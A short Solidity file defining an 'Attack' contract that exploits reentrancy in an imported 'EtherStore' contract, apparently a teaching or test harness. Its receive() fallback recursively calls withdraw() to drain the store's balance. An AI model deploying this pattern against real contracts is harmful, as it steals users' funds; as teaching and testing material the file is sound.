// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./EtherStore.sol";

contract Attack {
    EtherStore public immutable store;

    // The cast also works for CEI/Guard versions: the function selectors are the same.
    constructor(address _store) { store = EtherStore(_store); }

    function attack() external payable {
        require(msg.value == 1 ether, "need 1 ETH");
        store.deposit{value: 1 ether}();
        store.withdraw();
    }

    receive() external payable {
        if (address(store).balance >= 1 ether) {
            store.withdraw(); // recursion
        }
    }
}
